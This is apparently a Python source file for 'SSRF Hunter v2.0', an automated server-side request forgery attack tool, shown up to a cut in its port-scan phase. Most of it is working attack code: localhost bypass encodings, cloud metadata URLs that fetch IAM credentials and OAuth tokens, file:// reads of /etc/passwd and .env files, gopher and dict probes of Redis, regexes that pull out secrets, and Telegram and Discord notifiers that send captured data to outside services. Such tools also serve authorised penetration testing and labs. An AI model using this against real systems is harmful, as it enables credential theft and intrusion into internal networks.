#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════╗
║              SSRF HUNTER v2.0 — Automated SSRF Toolkit              ║
╚══════════════════════════════════════════════════════════════════════╝

Usage:
  python ssrf_hunter.py -u "https://target.com/api?url=x"
  python ssrf_hunter.py -u "https://target.com/stock" -p "stockApi" -m POST
  python ssrf_hunter.py -f urls.txt -d your-oob.com
  python ssrf_hunter.py -u "https://t.com" -p "url" --telegram-token T --telegram-chat C
  python ssrf_hunter.py -h
"""

import argparse, json, os, re, subprocess, sys, threading, time, uuid
import urllib.parse, urllib3
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional, Tuple, Any

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import requests
    from requests.exceptions import RequestException, Timeout, ConnectionError as ReqConnError
except ImportError:
    print("[!] pip install requests"); sys.exit(1)

# ══════════════════════════════════════════════════════════════
#  COLORS
# ══════════════════════════════════════════════════════════════
NO_COLOR = False
def _c(code, s): return s if NO_COLOR else f"\033[{code}m{s}\033[0m"
def red(s):      return _c(91, s)
def green(s):    return _c(92, s)
def yellow(s):   return _c(93, s)
def blue(s):     return _c(94, s)
def cyan(s):     return _c(96, s)
def bold(s):     return _c(1,  s)
def dim(s):      return _c(2,  s)
def magenta(s):  return _c(95, s)

LOG_LOCK = threading.Lock()
def log(level, msg):
    ts = dim(datetime.now().strftime("%H:%M:%S"))
    labels = {
        "INFO":     blue("[INFO]"),
        "SUCCESS":  green("[✓]"),
        "FOUND":    bold(green("[🎯 FOUND]")),
        "CRITICAL": bold(red("[🔥 CRITICAL]")),
        "WARN":     yellow("[!]"),
        "ERROR":    red("[✗]"),
        "DEBUG":    cyan("[~]"),
        "SKIP":     dim("[SKIP]"),
        "PHASE":    bold(blue("[PHASE]")),
        "OOB":      bold(cyan("[OOB]")),
    }
    if NO_COLOR:
        ts = datetime.now().strftime("%H:%M:%S")
    label = labels.get(level, f"[{level}]")
    with LOG_LOCK:
        print(f"{ts} {label} {msg}", flush=True)

BANNER = """
  ███████╗███████╗██████╗ ███████╗    ██╗  ██╗██╗   ██╗███╗   ██╗████████╗███████╗██████╗
  ██╔════╝██╔════╝██╔══██╗██╔════╝    ██║  ██║██║   ██║████╗  ██║╚══██╔══╝██╔════╝██╔══██╗
  ███████╗███████╗██████╔╝█████╗      ███████║██║   ██║██╔██╗ ██║   ██║   █████╗  ██████╔╝
  ╚════██║╚════██║██╔══██╗██╔══╝      ██╔══██║██║   ██║██║╚██╗██║   ██║   ██╔══╝  ██╔══██╗
  ███████║███████║██║  ██║██║         ██║  ██║╚██████╔╝██║ ╚████║   ██║   ███████╗██║  ██║
  ╚══════╝╚══════╝╚═╝  ╚═╝╚═╝         ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
                                                                                   v2.0
"""

# ══════════════════════════════════════════════════════════════
#  PAYLOADS
# ══════════════════════════════════════════════════════════════

LOCALHOST_BYPASSES = [
    # ── Core (test first) ──────────────────────────────────────
    "http://127.0.0.1",
    "http://localhost",
    "http://0",
    "http://0.0.0.0",
    # ── IPv6 ──────────────────────────────────────────────────
    "http://[::1]",
    "http://[::ffff:127.0.0.1]",
    "http://[::ffff:7f00:1]",
    # ── Short forms ──────────────────────────────────────────
    "http://127.1",
    "http://127.0.1",
    "http://127.00.00.01",
    # ── Numeric encodings ─────────────────────────────────────
    "http://2130706433",        # decimal
    "http://0x7f000001",        # hex
    "http://0177.0.0.1",        # octal
    "http://0177.00.00.01",
    "http://0x7f.0x0.0x0.0x1",
    # ── DNS tricks ────────────────────────────────────────────
    "http://localtest.me",
    "http://localhost.localdomain",
    "http://127.0.0.1.nip.io",
    "http://127.0.0.1.xip.io",
    # ── HTTPS ─────────────────────────────────────────────────
    "https://127.0.0.1",
    "https://localhost",
    # ── URL parser confusion ──────────────────────────────────
    "http://google.com@127.0.0.1",
    "http://127.0.0.1#@google.com",
    "http://127.0.0.1\\@google.com",
    "http://127.0.0.1%2F@google.com",
    # ── With common ports ─────────────────────────────────────
    "http://127.0.0.1:80",
    "http://127.0.0.1:443",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:8000",
    "http://127.0.0.1:8443",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:9200",
]

CLOUD_METADATA = {
    "AWS_IMDSv1": {
        "urls": [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "http://169.254.169.254/latest/user-data/",
            "http://169.254.169.254/latest/dynamic/instance-identity/document",
        ],
        "headers":    {},
        "indicators": ["ami-id", "instance-id", "local-ipv4", "security-credentials"],
    },
    "AWS_Bypass": {
        "urls": [
            "http://169.254.169.254.nip.io/latest/meta-data/",
            "http://[::ffff:169.254.169.254]/latest/meta-data/",
            "http://2852039166/latest/meta-data/",
            "http://0xA9FEA9FE/latest/meta-data/",
            "http://0251.0376.0251.0376/latest/meta-data/",
        ],
        "headers":    {},
        "indicators": ["ami-id", "instance-id", "local-ipv4"],
    },
    "GCP": {
        "urls": [
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        ],
        "headers":    {"Metadata-Flavor": "Google"},
        "indicators": ["computeMetadata", "serviceAccounts", "ya29."],
    },
    "Azure": {
        "urls": [
            "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
        ],
        "headers":    {"Metadata": "true"},
        "indicators": ["azEnvironment", "location", "access_token"],
    },
    "DigitalOcean": {
        "urls":       ["http://169.254.169.254/metadata/v1/"],
        "headers":    {},
        "indicators": ["droplet_id", "hostname", "region"],
    },
    "Oracle": {
        "urls":       ["http://169.254.169.254/opc/v1/instance/"],
        "headers":    {},
        "indicators": ["compartmentId", "instanceId"],
    },
    "Alibaba": {
        "urls":       ["http://100.100.100.200/latest/meta-data/"],
        "headers":    {},
        "indicators": ["instance-id", "region-id", "AccessKeyId"],
    },
}

ALT_PROTOCOLS = [
    ("file:///etc/passwd",                              "LFI_passwd"),
    ("file:///etc/hosts",                               "LFI_hosts"),
    ("file:///proc/self/environ",                       "LFI_environ"),
    ("file:///var/www/html/config.php",                 "LFI_config"),
    ("file:///app/.env",                                "LFI_env"),
    ("file://C:/Windows/win.ini",                       "LFI_windows"),
    ("gopher://127.0.0.1:6379/_PING%0D%0A",             "Gopher_Redis"),
    ("dict://127.0.0.1:6379/info",                      "Dict_Redis"),
    ("dict://127.0.0.1:11211/stats",                    "Dict_Memcached"),
    ("ftp://127.0.0.1:21",                              "FTP"),
]

COMMON_PARAMS = [
    "url", "uri", "path", "dest", "redirect", "link", "target", "rurl",
    "domain", "host", "reference", "website", "src", "source",
    "callback", "callback_url", "notification_url",
    "webhook", "webhook_url", "hook_url",
    "feed", "feed_url", "rss_url",
    "import", "import_url", "upload", "upload_url",
    "fetch", "fetch_url", "proxy", "proxy_url",
    "site", "location", "return", "returnUrl", "return_url",
    "next", "forward", "data", "resource",
    "endpoint", "api_url", "api_endpoint", "service_url",
    "image_url", "img_url", "avatar_url",
    "doc_url", "document_url", "file_url", "pdf_url",
    "template", "template_url", "remote_url", "external_url",
    "mirror", "download", "from", "open", "preview", "p", "u",
    "stockApi", "imageUrl", "webhookUrl", "callbackUrl",
]

INTERNAL_PORTS = [
    80, 443, 8080, 8000, 8443, 8888, 3000, 5000,  # Web
    3306, 5432, 27017, 6379, 11211, 9200, 5984,    # DB
    22, 21, 25, 389, 636,                           # Infra
    9090, 4848, 7001, 9000, 15672, 5601, 2379,      # Admin
]

SENSITIVE_PATTERNS = {
    "AWS_Access_Key":  r"(?:ASIA|AKIA|AROA|AIDA)[A-Z0-9]{16}",
    "AWS_Secret":      r'"SecretAccessKey"\s*:\s*"[^"]{20,}"',
    "GCP_Token":       r"ya29\.[0-9A-Za-z\-_]{20,}",
    "Cloud_Metadata":  r"(?:ami-id|instance-id|local-ipv4|security-credentials|AccessKeyId)",
    "Private_IP":      r"\b(?:10|172\.(?:1[6-9]|2\d|3[01])|192\.168)\.\d{1,3}\.\d{1,3}\b",
    "Redis_Response":  r"(?:\+PONG|\+OK|\-ERR|\*\d+\r|\$\d+\r)",
    "Elasticsearch":   r'"_index"\s*:|"hits"\s*:',
    "Passwd_File":     r"root:x:0:0",
    "Env_Secrets":     r"(?:SECRET|PASSWORD|TOKEN|API_KEY)\s*=\s*\S+",
    "Internal_Error":  r"(?:connection refused|connection reset|no route to host|127\.0\.0\.|10\.\d+\.\d+\.\d+)",
}

# ══════════════════════════════════════════════════════════════
#  NOTIFIER
# ══════════════════════════════════════════════════════════════

class Notifier:
    def __init__(self, telegram_token=None, telegram_chat=None, discord_webhook=None):
        self.tg_token  = telegram_token
        self.tg_chat   = telegram_chat
        self.discord   = discord_webhook
        self.enabled   = bool(telegram_token or discord_webhook)

    def send(self, title, body, severity="INFO"):
        if not self.enabled: return
        emoji = {"CRITICAL":"🔥","FOUND":"🎯","HIGH":"🟠","INFO":"ℹ️","WARN":"⚠️"}.get(severity.upper(),"📌")
        msg = f"{emoji} *SSRF HUNTER — {title}*\n\n{body}\n\n`{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`"
        if self.tg_token and self.tg_chat:
            try:
                requests.post(f"https://api.telegram.org/bot{self.tg_token}/sendMessage",
                              json={"chat_id": self.tg_chat, "text": msg, "parse_mode": "Markdown"},
                              timeout=10)
                log("SUCCESS", "Telegram notification sent")
            except Exception as e:
                log("ERROR", f"Telegram: {e}")
        if self.discord:
            try:
                color = {"CRITICAL":0xFF0000,"HIGH":0xFF6600,"FOUND":0x00FF88}.get(severity.upper(),0x0099FF)
                requests.post(self.discord, json={"embeds":[{
                    "title": f"🎯 {title}", "description": body, "color": color,
                    "timestamp": datetime.utcnow().isoformat(), "footer": {"text":"SSRF Hunter v2.0"}
                }]}, timeout=10)
                log("SUCCESS", "Discord notification sent")
            except Exception as e:
                log("ERROR", f"Discord: {e}")

# ══════════════════════════════════════════════════════════════
#  OOB HANDLER
# ══════════════════════════════════════════════════════════════

class OOBHandler:
    def __init__(self, domain=None, wait=5):
        self.custom_domain = domain
        self.wait          = wait
        self.mode          = "none"
        self.oob_domain    = None
        self.webhook_uuid  = None
        self._setup()

    def _setup(self):
        if self.custom_domain:
            self.oob_domain = self.custom_domain
            self.mode = "custom"
            log("OOB", f"Using custom domain: {bold(self.oob_domain)}")
            return
        # Try webhook.site
        try:
            r = requests.post("https://webhook.site/token",
                              headers={"Accept": "application/json"}, timeout=12)
            if r.status_code == 201:
                self.webhook_uuid = r.json()["uuid"]
                self.oob_domain   = f"webhook.site/{self.webhook_uuid}"
                self.mode         = "webhook_site"
                log("OOB", f"webhook.site ready → {bold('https://'+self.oob_domain)}")
                return
        except Exception as e:
            log("WARN", f"webhook.site unavailable: {e}")
        log("WARN", "No OOB handler — OOB phase will be skipped. Response-based detection still runs.")
        self.mode = "none"

    def url(self, tag=""):
        if self.mode == "none" or not self.oob_domain: return ""
        safe = re.sub(r"[^a-zA-Z0-9\-]", "-", tag)[:25].strip("-")
        if self.mode == "webhook_site":
            return f"https://webhook.site/{self.webhook_uuid}?ssrf={safe}"
        return f"http://{safe}.{self.oob_domain}"

    def check(self, tag="", wait=None):
        if self.mode == "none": return []
        w = wait if wait is not None else self.wait
        log("DEBUG", f"Waiting {w}s for OOB callback (tag={tag})…")
        time.sleep(w)
        if self.mode == "webhook_site":
            try:
                r = requests.get(
                    f"https://webhook.site/token/{self.webhook_uuid}/requests",
                    timeout=10)
                if r.status_code == 200:
                    all_reqs = r.json().get("data", [])
                    matched  = [x for x in all_reqs if tag in x.get("url","")]
                    return matched if matched else (all_reqs[-3:] if all_reqs else [])
            except Exception as e:
                log("DEBUG", f"webhook.site poll: {e}")
        elif self.mode == "custom":
            log("OOB", "Custom domain: check your server logs manually")
        return []

# ══════════════════════════════════════════════════════════════
#  CORE TESTER
# ══════════════════════════════════════════════════════════════

class SSRFTester:
    def __init__(self, oob, notifier, timeout=10, threads=5, post_type="auto",
                 cookies=None, extra_headers=None):
        self.oob       = oob
        self.notifier  = notifier
        self.timeout   = timeout
        self.threads   = threads
        self.post_type = post_type
        self.session   = requests.Session()
        self.session.headers.update({
            "User-Agent":      "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                               "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
            "Accept":          "text/html,application/xhtml+xml,application/json,*/*",
            "Accept-Language": "en-US,en;q=0.9",
        })
        # Inject cookies if provided (--cookie "name=val; name2=val2")
        if cookies:
            for pair in cookies.split(";"):
                pair = pair.strip()
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    self.session.cookies.set(k.strip(), v.strip())
        # Inject extra headers if provided (--header "X-Auth: token")
        if extra_headers:
            for pair in extra_headers:
                if ":" in pair:
                    k, v = pair.split(":", 1)
                    self.session.headers[k.strip()] = v.strip()
        self._lock   = threading.Lock()
        self.results = []

    # ── HTTP helpers ──────────────────────────────────────────

    def _req(self, url, method="GET", params=None, data=None, json_body=None,
             extra_headers=None, allow_redirects=False):
        kw = dict(timeout=self.timeout, allow_redirects=allow_redirects, verify=False)
        if params:        kw["params"]  = params
        if data:          kw["data"]    = data
        if json_body:     kw["json"]    = json_body
        hdrs = dict(self.session.headers)
        if extra_headers: hdrs.update(extra_headers)
        kw["headers"] = hdrs
        t0 = time.monotonic()
        try:
            fn = {"GET":self.session.get,"POST":self.session.post,
                  "PUT":self.session.put,"PATCH":self.session.patch}.get(method.upper(), self.session.get)
            resp = fn(url, **kw)
            elapsed = round(time.monotonic()-t0, 3)
            # Attach raw request snapshot to response for evidence
            resp._raw_request = self._format_raw_request(resp, method)
            return resp, elapsed
        except Timeout:
            return None, float(self.timeout)
        except (ReqConnError, RequestException):
            return None, 0.0

    def _format_raw_request(self, resp, method):
        """Build a readable raw HTTP request string from the PreparedRequest."""
        try:
            req = resp.request
            lines = [f"{req.method} {req.path_url} HTTP/1.1"]
            for k, v in req.headers.items():
                lines.append(f"{k}: {v}")
            lines.append("")
            if req.body:
                body = req.body if isinstance(req.body, str) else req.body.decode("utf-8","replace")
                lines.append(body[:500])
            return "\n".join(lines)
        except Exception:
            return "(could not reconstruct request)"

    def _format_raw_response(self, resp):
        """Build a readable raw HTTP response string."""
        try:
            lines = [f"HTTP/1.1 {resp.status_code} {resp.reason}"]
            for k, v in resp.headers.items():
                lines.append(f"{k}: {v}")
            lines.append("")
            lines.append(resp.text[:800])
            return "\n".join(lines)
        except Exception:
            return "(could not reconstruct response)"

    def _inject(self, base_url, param, payload, method="GET", extra_headers=None):
        """Inject payload into URL param (GET) or request body (POST/PUT/PATCH)."""
        if method.upper() == "GET":
            parsed = urllib.parse.urlparse(base_url)
            qs     = dict(urllib.parse.parse_qsl(parsed.query))
            qs[param] = payload
            # Rebuild URL without old query
            clean = urllib.parse.urlunparse(parsed._replace(query=""))
            return self._req(clean, "GET", params=qs, extra_headers=extra_headers)
        else:
            # ── Determine body format ─────────────────────────────
            # auto: try to detect from existing Content-Type header, else try form first
            use_json = False
            if self.post_type == "json":
                use_json = True
            elif self.post_type == "form":
                use_json = False
            else:
                # auto: detect from URL or just try form (works for most SSRF labs)
                use_json = False

            if use_json:
                return self._req(base_url, method, json_body={param: payload},
                                 extra_headers=extra_headers)
            else:
                return self._req(base_url, method, data={param: payload},
                                 extra_headers=extra_headers)

    # ── Baseline ──────────────────────────────────────────────
    # Strategy:
    #   1. Use the ORIGINAL param value from the URL (most realistic)
    #   2. If no original value → use https://example.com (reliable, always resolves)
    #   3. Make 2 baseline requests and pick the more stable one
    #   Never use an invalid/unresolvable domain — it may cause the server to hang or error

    def _get_original_value(self, base_url, param):
        """Extract original value of param from URL query string."""
        parsed = urllib.parse.urlparse(base_url)
        qs     = dict(urllib.parse.parse_qsl(parsed.query))
        return qs.get(param, "")

    def _baseline(self, base_url, param, method):
        orig_val = self._get_original_value(base_url, param)

        # Priority 1: original value is a real URL — best baseline (server knows it)
        if orig_val and orig_val.startswith(("http://","https://")):
            r, t = self._inject(base_url, param, orig_val, method)
            if r is not None:
                log("DEBUG", f"Baseline using original value: {orig_val[:60]}")
                return r, t

        # Priority 2: example.com — always resolves, most servers handle gracefully
        r, t = self._inject(base_url, param, "https://example.com", method)
        if r is not None:
            log("DEBUG", "Baseline using https://example.com")
            return r, t

        # Priority 3: empty value or original non-URL value
        if orig_val:
            r, t = self._inject(base_url, param, orig_val, method)
            if r is not None:
                log("DEBUG", f"Baseline using original non-URL value: {orig_val[:40]}")
                return r, t

        # Priority 4: blank param value
        r, t = self._inject(base_url, param, "", method)
        if r is not None:
            log("DEBUG", "Baseline using empty value")
            return r, t

        log("WARN", f"Baseline FAILED for param={param} — all attempts returned None")
        return None, 0.0

    def _probe_reachable(self, base_url, method) -> bool:
        """
        Quick reachability probe before running all phases.
        Sends request with original params untouched.
        Returns True if server responds at all.
        """
        try:
            resp, _ = self._req(base_url, method)
            if resp is not None:
                log("DEBUG", f"Reachability probe: OK (status={resp.status_code})")
                return True
            log("WARN", f"Reachability probe FAILED — server unreachable or SSL error")
            return False
        except Exception:
            return False

    # ── Response diff + confidence ─────────────────────────────

    def _diff(self, r_base, r_test, t_base=0.0, t_test=0.0):
        """
        Returns (is_finding, reasons, confidence_pct).
        Confidence rules:
          sensitive data     → 90-95%
          OOB confirmed      → 85%
          status+size diff   → 70%
          status diff only   → 40%  (often just error codes, not SSRF)
          size diff only     → 50%
          timing diff only   → 25%  (too many false positives)
          4xx status         → -20  (penalty: target rejecting, not internal)
        Minimum confidence to record as finding: 45%
        """
        reasons    = []
        confidence = 0
        if r_test is None:
            return False, [], 0

        body_test = (r_test.text or "")[:8000]

        # ── Sensitive data — highest value ───────────────────
        for name, pattern in SENSITIVE_PATTERNS.items():
            if re.search(pattern, body_test, re.IGNORECASE):
                reasons.append(f"sensitive:{name}")
                confidence = max(confidence, 90)

        if r_base is None:
            is_finding = confidence >= 45
            return is_finding, reasons, confidence

        body_base = (r_base.text or "")[:8000]

        # ── Status code change ───────────────────────────────
        status_changed = r_base.status_code != r_test.status_code
        if status_changed:
            reasons.append(f"status:{r_base.status_code}→{r_test.status_code}")
            confidence = max(confidence, 45)  # status change alone = just above threshold

        # ── Penalty: 4xx response = target rejecting our req ─
        # 405 "Method Not Allowed", 400 "Bad Request" = NOT internal service responding
        # These are the SERVER telling us "no", not an internal service
        if r_test.status_code in [400, 405, 406, 415, 422, 429]:
            confidence = max(0, confidence - 25)
            reasons.append(f"noise_hint:4xx_rejection({r_test.status_code})")

        # ── Response size diff ───────────────────────────────────
        # Ratio-only — no absolute floor so small responses aren't missed.
        # Don't boost confidence from size when status is a 4xx rejection —
        # the error body is just different from the normal body, not SSRF signal.
        l1, l2 = len(body_base), len(body_test)
        abs_diff = abs(l1 - l2)
        is_4xx_rejection = r_test.status_code in [400, 405, 406, 415, 422, 429]
        if l1 > 0 and abs_diff > 0 and not is_4xx_rejection:
            ratio = abs_diff / max(l1, 1)
            if ratio >= 0.20:   # 20%+ change is a real signal
                reasons.append(f"size:{l1}→{l2} ({ratio:.0%})")
                confidence = max(confidence, 50)
                # Status + size together = much stronger signal
                if status_changed:
                    confidence = max(confidence, 70)

        # ── Response headers revealing internal service ──────
        for hdr in ["server", "x-powered-by", "via", "x-backend"]:
            bv = r_base.headers.get(hdr, "")
            tv = r_test.headers.get(hdr, "")
            if bv != tv and tv:
                reasons.append(f"header:{hdr}={tv[:40]}")
                confidence = max(confidence, 65)

        # ── Timing diff — only meaningful if large AND no 4xx ─
        # Require >3s diff AND no 4xx status (otherwise it's just timeout on rejection)
        td = abs(t_base - t_test)
        if td > 3.0 and r_test.status_code not in [400,405,406,415,422,429]:
            reasons.append(f"timing:{t_base:.1f}s→{t_test:.1f}s")
            confidence = max(confidence, 25)  # timing alone = low confidence
            # Timing + size diff together = real blind SSRF signal
            if any("size:" in r for r in reasons):
                confidence = max(confidence, 60)

        # ── Validation/blocked message ── (green flag, not a finding itself)
        blocked_kw = ["not allowed","blocked","denied","forbidden","invalid url","ssrf detected"]
        if any(kw in body_test.lower() for kw in blocked_kw):
            reasons.append("validation_present")
            # Don't adjust confidence — this is just a hint for bypass attempts

        # ── Minimum threshold ────────────────────────────────
        # Only real_reasons (not validation_present, not noise_hints) count
        real_reasons = [r for r in reasons
                        if not r.startswith(("validation_present","noise_hint:"))]
        is_finding   = bool(real_reasons) and confidence >= 45

        return is_finding, reasons, confidence

    def _find_sensitive(self, text):
        found = []
        for name, pattern in SENSITIVE_PATTERNS.items():
            m = re.search(pattern, text[:6000], re.IGNORECASE)
            if m:
                found.append(f"{name}={m.group(0)[:60]}")
        return found

    def _print_evidence(self, finding):
        """Print the raw request/response to terminal so the user can verify immediately."""
        ev  = finding.get("evidence", {})
        sev = finding.get("severity", "medium")
        col = red if sev == "critical" else yellow if sev == "high" else cyan
        conf = finding.get("confidence", 0)
        print(f"\n  {col('┌─ EVIDENCE (' + sev.upper() + ' | confidence=' + str(conf) + '%) ─' + '─'*20)}")
        raw_req = ev.get("raw_request", "")
        raw_res = ev.get("raw_response", "")
        if raw_req:
            print(f"  {bold('► REQUEST:')}")
            for line in raw_req.splitlines()[:8]:
                print(f"  {dim('│')} {line}")
        if raw_res:
            print(f"  {bold('► RESPONSE (status=' + str(ev.get('http_status','?')) + '):')}")
            for line in raw_res.splitlines()[:12]:
                print(f"  {dim('│')} {line}")
        print(f"  {col('└─' + '─'*42)}\n")

    # ── Record ────────────────────────────────────────────────

    def _record(self, finding):
        with self._lock:
            self.results.append(finding)
        sev  = finding.get("severity", "medium")
        conf = finding.get("confidence", 0)
        if sev in ("critical", "high"):
            param   = finding.get("parameter", "?")
            payload = finding.get("payload", "?")
            target  = finding.get("target_url", "?")
            msg  = f"**Severity**: `{sev.upper()}` (confidence: {conf}%)\n"
            msg += f"**Param**: `{param}`\n"
            msg += f"**Payload**: `{payload[:80]}`\n"
            msg += f"**Target**: `{target[:80]}`\n"
            if finding.get("sensitive_data"):
                msg += f"**Data**: `{', '.join(finding['sensitive_data'][:3])}`\n"
            if finding.get("evidence"):
                ev = finding["evidence"]
                msg += f"\n**Request**:\n```\n{ev.get('raw_request','')[:300]}\n```\n"
                msg += f"**Response** (status={ev.get('http_status')}):\n```\n{ev.get('raw_response','')[:300]}\n```"
            self.notifier.send(f"SSRF {sev.upper()} Found!", msg, sev.upper())

    # ══════════════════════════════════════════════════════════
    # PHASE 1 — OOB external connectivity
    # ══════════════════════════════════════════════════════════

    def phase_oob(self, base_url, param, method):
        log("PHASE", f"[1/5] OOB external — {bold(param)}")

        if self.oob.mode == "none":
            log("SKIP", "No OOB configured — phase skipped")
            return {"phase":1,"status":"skipped","oob_received":False,"tag":None}

        tag  = f"p1-{re.sub(r'[^a-z0-9]','',param.lower())[:8]}-{int(time.time())%100000}"
        oob  = self.oob.url(tag)
        resp, elapsed = self._inject(base_url, param, oob, method)

        log("DEBUG", f"OOB payload sent: {oob[:60]} (status={getattr(resp,'status_code','None')})")
        log("DEBUG", f"OOB callback will be checked AFTER all phases to avoid blocking")

        # Return tag — caller will poll after all phases complete
        return {
            "phase":1, "name":"oob_external", "parameter":param,
            "payload":oob, "http_status": resp.status_code if resp else None,
            "elapsed":elapsed, "oob_received":False,
            "interactions":0, "status":"pending", "tag":tag,
        }

    # ══════════════════════════════════════════════════════════
    # PHASE 2 — Localhost bypass
    # ══════════════════════════════════════════════════════════

    def phase_localhost(self, base_url, param, method, extra_payloads=None):
        log("PHASE", f"[2/5] Localhost bypass — {bold(param)}")

        base_resp, base_time = self._baseline(base_url, param, method)

        if base_resp is None:
            log("ERROR", red(
                f"Baseline FAILED — server unreachable, SSL error, or needs auth\n"
                f"  Tip: add cookies with --cookie \"session=abc123\""
            ))
            return []

        # 405 baseline = wrong HTTP method for this endpoint
        if base_resp.status_code == 405:
            log("WARN", yellow(
                f"Baseline returned 405 Method Not Allowed (method={method})\n"
                f"  All payloads will also return 405 → no diff possible\n"
                f"  Fix: re-run with the correct method:\n"
                f"    -m POST    (most common for stock/webhook endpoints)\n"
                f"    -m PUT\n"
                f"  If you already passed -m POST and still get 405:\n"
                f"    the param might be in the URL only (use GET)"
            ))
            return []

        log("DEBUG", f"Baseline: status={base_resp.status_code} size={len(base_resp.text)} t={base_time:.2f}s")

        findings     = []
        payloads     = (extra_payloads or []) + LOCALHOST_BYPASSES
        blocked_flag = False

        for payload in payloads:
            resp, elapsed = self._inject(base_url, param, payload, method)
            if resp is None:
                continue

            body_lower = resp.text.lower()
            is_blocked = any(kw in body_lower for kw in
                             ["blocked","not allowed","denied","forbidden","invalid url"])
            if is_blocked and not blocked_flag:
                blocked_flag = True
                log("WARN", "🟢 GREEN FLAG: Validation found → continuing all bypasses…")

            is_finding, reasons, confidence = self._diff(base_resp, resp, base_time, elapsed)
            sensitive = self._find_sensitive(resp.text)
            if sensitive:
                is_finding  = True
                confidence  = max(confidence, 90)

            # Only record if passes confidence threshold
            real_reasons = [r for r in reasons
                            if not r.startswith(("validation_present","noise_hint:"))]
            if not is_finding or not real_reasons:
                continue

            severity = ("critical" if sensitive or confidence >= 85 else
                        "high"     if confidence >= 65 else "medium")

            finding = {
                "phase": 2, "name": "localhost_ssrf", "type": "basic_ssrf",
                "target_url": base_url, "parameter": param, "payload": payload,
                "http_status": resp.status_code, "response_size": len(resp.text),
                "elapsed": elapsed, "diff_reasons": real_reasons,
                "sensitive_data": sensitive, "severity": severity,
                "confidence": confidence,
                # ── Evidence: full req + resp for manual verification ──
                "evidence": {
                    "raw_request":  getattr(resp, "_raw_request", ""),
                    "raw_response": self._format_raw_response(resp),
                    "http_status":  resp.status_code,
                    "response_size": len(resp.text),
                },
            }
            sev_col = red if severity == "critical" else yellow if severity == "high" else cyan
            log("FOUND", f"payload={bold(payload)}")
            log("FOUND", f"  confidence={bold(sev_col(str(confidence)+'%'))} "
                         f"reasons={real_reasons}")
            if sensitive:
                log("CRITICAL", f"  Sensitive: {sensitive}")

            # Print evidence block to terminal immediately
            self._print_evidence(finding)

            findings.append(finding)
            self._record(finding)

            time.sleep(0.05)

        if not findings:
            log("DEBUG", f"Localhost: no confirmed findings ({len(payloads)} payloads, threshold=45%)")
        return findings

    # ══════════════════════════════════════════════════════════
    # PHASE 3 — Cloud metadata
    # ══════════════════════════════════════════════════════════

    def phase_cloud(self, base_url, param, method):
        log("PHASE", f"[3/5] Cloud metadata — {bold(param)}")
        findings = []

        for provider, cfg in CLOUD_METADATA.items():
            for url in cfg["urls"][:2]:  # First 2 URLs per provider
                resp, elapsed = self._inject(base_url, param, url, method,
                                              extra_headers=cfg["headers"] or None)
                if resp is None:
                    continue

                indicators = [ind for ind in cfg["indicators"] if ind in resp.text]
                sensitive  = self._find_sensitive(resp.text)

                if (indicators or sensitive) and resp.status_code == 200 and len(resp.text) > 20:
                    finding = {
                        "phase":3, "name":"cloud_metadata_ssrf", "type":"cloud_metadata",
                        "target_url":base_url, "parameter":param, "payload":url,
                        "provider":provider, "http_status":resp.status_code,
                        "response_size":len(resp.text), "response_preview":resp.text[:600],
                        "indicators":indicators, "sensitive_data":sensitive,
                        "elapsed":elapsed, "severity":"critical",
                    }
                    log("CRITICAL", f"Cloud metadata exposed! provider={provider}")
                    log("CRITICAL", f"  Preview: {resp.text[:120]}")
                    findings.append(finding)
                    self._record(finding)
                    break  # one confirmed per provider is enough

                time.sleep(0.05)

        if not findings:
            log("DEBUG", "Cloud metadata: nothing exposed")
        return findings

    # ══════════════════════════════════════════════════════════
    # PHASE 4 — Alternative protocols
    # ══════════════════════════════════════════════════════════

    def phase_protocols(self, base_url, param, method):
        log("PHASE", f"[4/5] Alt protocols — {bold(param)}")
        base_resp, base_time = self._baseline(base_url, param, method)

        if base_resp is None:
            log("WARN", "Protocols phase: baseline failed — will rely on sensitive-data detection only")

        findings = []

        for payload, ptype in ALT_PROTOCOLS:
            resp, elapsed = self._inject(base_url, param, payload, method)
            if resp is None:
                continue

            is_finding, reasons, confidence = self._diff(base_resp, resp, base_time, elapsed)
            sensitive    = self._find_sensitive(resp.text)
            if sensitive:
                is_finding = True
                confidence = max(confidence, 90)

            real_reasons = [r for r in reasons
                            if not r.startswith(("validation_present","noise_hint:"))]

            # If baseline was None, only report sensitive-data hits (high confidence)
            if base_resp is None and not sensitive:
                continue

            if not is_finding or not real_reasons:
                continue

            severity = ("critical" if sensitive or "passwd" in resp.text.lower() else
                        "high"     if confidence >= 65 else "medium")
            finding = {
                "phase": 4, "name": "protocol_ssrf", "type": ptype,
                "target_url": base_url, "parameter": param, "payload": payload,
                "http_status": resp.status_code, "response_size": len(resp.text),
                "diff_reasons": real_reasons, "sensitive_data": sensitive,
                "elapsed": elapsed, "severity": severity, "confidence": confidence,
                "evidence": {
                    "raw_request":  getattr(resp, "_raw_request", ""),
                    "raw_response": self._format_raw_response(resp),
                    "http_status":  resp.status_code,
                },
            }
            log("FOUND", f"Protocol SSRF! type={ptype} confidence={confidence}%")
            self._print_evidence(finding)
            findings.append(finding)
            self._record(finding)

            time.sleep(0.05)

        return findings

    # ══════════════════════════════════════════════════════════
    # PHASE 5 (DEEP) — Port scan
    # ══════════════════════════════════════════════════════════

    def phase_portscan(self, base_url, param, method, host="127.0.0.1"):
        log("PHASE", f"[5/5-DEEP] Port scan {host} via {bold(param)}")

        # Calibrate: closed port timing
        _, closed_time = self._inject(base_url, param, f"http://{host}:19991", method)
        closed_time    = max(closed_time or 0, 0.5)
        log("DEBUG", f"Closed port baseline: {closed_time:.2f}s")

        findings  = []

